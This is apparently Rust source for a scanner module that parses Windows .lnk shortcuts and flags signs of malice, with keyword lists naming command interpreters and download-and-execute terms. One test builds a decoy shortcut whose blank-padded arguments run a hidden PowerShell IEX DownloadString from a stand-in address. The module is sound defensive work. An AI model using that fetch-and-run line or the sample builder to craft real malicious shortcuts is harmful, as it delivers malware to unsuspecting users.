//! Looks at Windows shortcuts (`.lnk`).
//!
//! A shortcut names a program and what it is told. Shortcuts are sent in place of documents:
//! they show the picture of a document and start a command line that loads and runs the rest.
//! The target, the arguments and the other text of the shortcut are read and searched.

use crate::document::DocumentFeatures;

/// The bytes a shortcut starts with: the length of its header and its class identifier.
pub const MAGIC: [u8; 20] = [
    0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46,
];

/// Programs that run what they are told on their command line.
const INTERPRETERS: &[&str] = &[
    "cmd",
    "powershell",
    "pwsh",
    "mshta",
    "wscript",
    "cscript",
    "rundll32",
    "regsvr32",
    "msiexec",
    "certutil",
    "bitsadmin",
    "conhost",
    "forfiles",
    "wmic",
    "curl",
    "ssh",
    "ftp",
    "odbcconf",
    "pcalua",
    "scriptrunner",
    "bash",
    "wsl",
];

/// Endings that say an icon is that of a document or picture.
const DOCUMENT_ICONS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "zip",
];

/// Words on a command line that load or unpack what is then run.
const LOADS: &[&str] = &[
    "http://",
    "https://",
    "ftp://",
    "\\\\",
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "iwr ",
    "start-bitstransfer",
    "urlcache",
    "/transfer",
    "frombase64string",
    "-enc ",
    "-encodedcommand",
    "iex",
    "invoke-expression",
];

/// What a shortcut says.
#[derive(Debug, Default, PartialEq)]
struct Shortcut {
    target: String,
    name: String,
    relative_path: String,
    working_folder: String,
    arguments: String,
    icon: String,
    /// How the window of the program is shown: 7 is minimized.
    show: u32,
    /// How many bytes follow the end of the shortcut.
    after_end: usize,
}

fn u16_at(data: &[u8], at: usize) -> Option<usize> {
    Some(u16::from_le_bytes(data.get(at..at.checked_add(2)?)?.try_into().ok()?) as usize)
}

fn u32_at(data: &[u8], at: usize) -> Option<usize> {
    Some(u32::from_le_bytes(data.get(at..at.checked_add(4)?)?.try_into().ok()?) as usize)
}

/// Text that ends at a zero byte, with one byte for a character.
fn ended_text(data: &[u8]) -> String {
    data.iter()
        .take_while(|&&byte| byte != 0)
        .map(|&byte| byte as char)
        .collect()
}

/// Text that ends at a zero, with two bytes for a character.
fn ended_wide_text(data: &[u8]) -> String {
    let units: Vec<u16> = data
        .chunks_exact(2)
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .take_while(|&unit| unit != 0)
        .collect();
    String::from_utf16_lossy(&units)
}

/// Reads a shortcut. `None` if the bytes are not one.
fn shortcut(data: &[u8]) -> Option<Shortcut> {
    if !data.starts_with(&MAGIC) || data.len() < 76 {
        return None;
    }
    let flags = u32_at(data, 20)?;
    let mut found = Shortcut {
        show: u32_at(data, 60)? as u32,
        ..Shortcut::default()
    };
    let mut at = 76;
    // The list of what the target is made of
    if flags & 0x01 != 0 {
        at += 2 + u16_at(data, at)?;
    }
    // Where the target is: a path on a disk
    if flags & 0x02 != 0 {
        let size = u32_at(data, at)?;
        let rest = data.get(at..)?;
        let info = &rest[..size.min(rest.len())];
        let has_local_path = u32_at(info, 8).is_some_and(|info_flags| info_flags & 1 != 0);
        if let (true, Some(path_at)) = (has_local_path, u32_at(info, 16)) {
            found.target = ended_text(info.get(path_at..).unwrap_or(&[]));
            // The same path with two bytes for a character, in the longer form of the header
            let wide_at =
                u32_at(info, 28).filter(|_| u32_at(info, 4).is_some_and(|size| size >= 36));
            if let Some(wide) = wide_at.and_then(|wide_at| info.get(wide_at..)) {
                let wide = ended_wide_text(wide);
                if !wide.is_empty() {
                    found.target = wide;
                }
            }
        }
        at = at.checked_add(size.max(4))?;
    }
    // The texts: a count of characters, then the characters
    let is_wide = flags & 0x80 != 0;
    let mut text = |has: bool| -> Option<String> {
        if !has {
            return Some(String::new());
        }
        let count = u16_at(data, at)?;
        let length = count * if is_wide { 2 } else { 1 };
        let bytes = data.get(at + 2..at + 2 + length)?;
        at += 2 + length;
        Some(match is_wide {
            true => {
                let units: Vec<u16> = bytes
                    .chunks_exact(2)
                    .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
                    .collect();
                String::from_utf16_lossy(&units)
            }
            false => bytes.iter().map(|&byte| byte as char).collect(),
        })
    };
    // What cannot be read of a shortcut that is cut off is left empty
    found.name = text(flags & 0x04 != 0).unwrap_or_default();
    found.relative_path = text(flags & 0x08 != 0).unwrap_or_default();
    found.working_folder = text(flags & 0x10 != 0).unwrap_or_default();
    found.arguments = text(flags & 0x20 != 0).unwrap_or_default();
    found.icon = text(flags & 0x40 != 0).unwrap_or_default();

    // Further blocks, each with its length and a mark. A length under four ends them
    let mut steps = 0;
    while let Some(size) = u32_at(data, at).filter(|_| steps < 64) {
        steps += 1;
        if size < 4 {
            at += 4;
            break;
        }
        let rest = data.get(at..).unwrap_or(&[]);
        let block = &rest[..size.min(rest.len())];
        // The target as a path with variables such as %windir% in it
        if u32_at(block, 4) == Some(0xa000_0001) && found.target.is_empty() {
            let wide = ended_wide_text(block.get(268..).unwrap_or(&[]));
            found.target = match wide.is_empty() {
                true => ended_text(block.get(8..).unwrap_or(&[])),
                false => wide,
            };
        }
        at = at.saturating_add(size);
    }
    found.after_end = data.len().saturating_sub(at);
    if found.target.is_empty() {
        found.target = found.relative_path.clone();
    }
    Some(found)
}

/// Looks at a Windows shortcut.
pub fn examine(data: &[u8]) -> DocumentFeatures {
    let mut features = DocumentFeatures {
        description: "Windows shortcut".to_string(),
        ..DocumentFeatures::default()
    };
    features.search(data);
    let Some(found) = shortcut(data) else {
        features
            .analysis_notes
            .push("the shortcut could not be read: its start is broken".to_string());
        return features;
    };
    for text in [&found.target, &found.arguments, &found.name, &found.icon] {
        features.text.push_str(text);
        features.text.push('\n');
    }

    // The program that is started, without its folder and ending
    let program = found
        .target
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    let program = program.strip_suffix(".exe").unwrap_or(&program).to_string();
    let runs_command = INTERPRETERS.contains(&program.as_str());
    let lower = found.arguments.to_ascii_lowercase();
    let shown = found
        .arguments
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let command = format!("{} {shown}", found.target);
    let command = command.trim();

    if runs_command {
        features.found(
            "lnk_runs_command",
            "The shortcut starts a program that runs what it is told on its command line",
            6,
            command,
        );
    } else if !found.target.is_empty() {
        features.found("lnk_target", "What the shortcut starts", 0, command);
    }
    if let Some(word) = LOADS.iter().find(|word| lower.contains(*word)) {
        features.found(
            "lnk_loads_code",
            "The command line of the shortcut loads or unpacks what it then runs",
            5,
            &format!("{}: {command}", word.trim()),
        );
    }
    // Windows shows only the first 260 characters, and blanks push the rest out of sight
    let longest_gap = found
        .arguments
        .split(|character: char| !character.is_whitespace())
        .map(str::len)
        .max()
        .unwrap_or(0);
    let length = found.arguments.chars().count();
    if length > 260 || longest_gap >= 50 {
        features.found(
            "lnk_hidden_arguments",
            "The command line is longer than Windows shows, or padded with blanks, which hides it from the reader",
            3,
            &format!("{length} characters, longest run of blanks {longest_gap}"),
        );
    }
    if found.show == 7 && !found.arguments.is_empty() {
        features.found(
            "lnk_window_minimized",
            "The program is started with its window minimized",
            1,
            "",
        );
    }
    let icon_ending = found
        .icon
        .rsplit('.')
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    if found.icon.contains('.') && DOCUMENT_ICONS.contains(&icon_ending.as_str()) && runs_command {
        features.found(
            "lnk_document_icon",
            "The shortcut shows the icon of a document and starts a command line",
            3,
            &found.icon,
        );
    }
    if found.after_end > 16 {
        features.found(
            "lnk_data_after_end",
            "Data follows the end of the shortcut, where the command line can read it from",
            4,
            &format!("{} bytes", found.after_end),
        );
    }
    features
}

#[cfg(test)]
pub mod samples {
    //! Shortcuts for tests.

    /// A shortcut to `target` with the given arguments and icon, with text of two bytes a
    /// character.
    pub fn shortcut(target: &str, arguments: &str, icon: &str, show: u32) -> Vec<u8> {
        let mut flags = 0x02 | 0x80u32;
        if !arguments.is_empty() {
            flags |= 0x20;
        }
        if !icon.is_empty() {
            flags |= 0x40;
        }
        let mut data = super::MAGIC.to_vec();
        data.extend(flags.to_le_bytes());
        data.resize(60, 0);
        data.extend(show.to_le_bytes());
        data.resize(76, 0);
        // Where the target is: lengths, flags, where the parts are, then the path
        let path = target.as_bytes();
        data.extend((28 + path.len() as u32 + 2).to_le_bytes());
        data.extend(28u32.to_le_bytes());
        data.extend(1u32.to_le_bytes());
        data.extend(0u32.to_le_bytes());
        data.extend(28u32.to_le_bytes());
        data.extend(0u32.to_le_bytes());
        data.extend((28 + path.len() as u32 + 1).to_le_bytes());
        data.extend(path);
        data.extend([0, 0]);
        for text in [arguments, icon] {
            if !text.is_empty() {
                let units: Vec<u16> = text.encode_utf16().collect();
                data.extend((units.len() as u16).to_le_bytes());
                data.extend(units.iter().flat_map(|unit| unit.to_le_bytes()));
            }
        }
        data.extend(0u32.to_le_bytes());
        data
    }
}

#[cfg(test)]
mod tests {
    use super::samples::shortcut as sample;
    use super::*;

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    #[test]
    fn a_shortcut_to_a_document_is_only_described() {
        let features = examine(&sample("C:\\Users\\a\\Documents\\notes.txt", "", "", 1));
        assert_eq!(features.description, "Windows shortcut");
        assert_eq!(ids(&features), ["lnk_target"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["C:\\Users\\a\\Documents\\notes.txt"]
        );
        assert_eq!(features.indicators[0].weight, 0);
    }

    #[test]
    fn a_shortcut_that_runs_a_command_line_is_found() {
        let arguments = format!(
            "/c start \"\" invoice.pdf{}& powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\"",
            " ".repeat(300)
        );
        let mut data = sample(
            "C:\\Windows\\System32\\cmd.exe",
            &arguments,
            "C:\\Program Files\\Reader\\invoice.pdf",
            7,
        );
        data.extend([0x41u8; 500]);
        let features = examine(&data);
        assert_eq!(
            ids(&features),
            [
                "lnk_runs_command",
                "lnk_loads_code",
                "lnk_hidden_arguments",
                "lnk_window_minimized",
                "lnk_document_icon",
                "lnk_data_after_end"
            ]
        );
        assert!(features.indicators[0].evidence[0]
            .starts_with("C:\\Windows\\System32\\cmd.exe /c start \"\" invoice.pdf & powershell"));
        assert_eq!(
            features.indicators[2].evidence,
            [format!(
                "{} characters, longest run of blanks 300",
                arguments.len()
            )]
        );
        assert_eq!(features.indicators[5].evidence, ["500 bytes"]);
        assert!(features.text.contains("http://198.51.100.7/a.ps1"));
    }

    #[test]
    fn a_target_with_variables_is_read_from_its_block() {
        // No path on a disk: the target is in the block for paths with variables
        let mut data = MAGIC.to_vec();
        data.extend(0x80u32.to_le_bytes());
        data.resize(76, 0);
        let mut block = 788u32.to_le_bytes().to_vec();
        block.extend(0xa000_0001u32.to_le_bytes());
        block.extend(b"%windir%\\system32\\mshta.exe\0");
        block.resize(268, 0);
        block.extend(
            "%windir%\\system32\\mshta.exe\0"
                .encode_utf16()
                .flat_map(|unit| unit.to_le_bytes()),
        );
        block.resize(788, 0);
        data.extend(block);
        data.extend(0u32.to_le_bytes());
        let features = examine(&data);
        assert_eq!(ids(&features), ["lnk_runs_command"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["%windir%\\system32\\mshta.exe"]
        );
    }

    #[test]
    fn broken_shortcuts_do_no_harm() {
        let good = sample("C:\\Windows\\System32\\cmd.exe", "/c calc", "a.pdf", 1);
        for length in 0..good.len() {
            examine(&good[..length]);
        }
        for at in 20..good.len() {
            let mut bad = good.clone();
            bad[at] = 0xff;
            examine(&bad);
        }
        let features = examine(b"not a shortcut");
        assert_eq!(
            features.analysis_notes,
            ["the shortcut could not be read: its start is broken"]
        );
    }
}
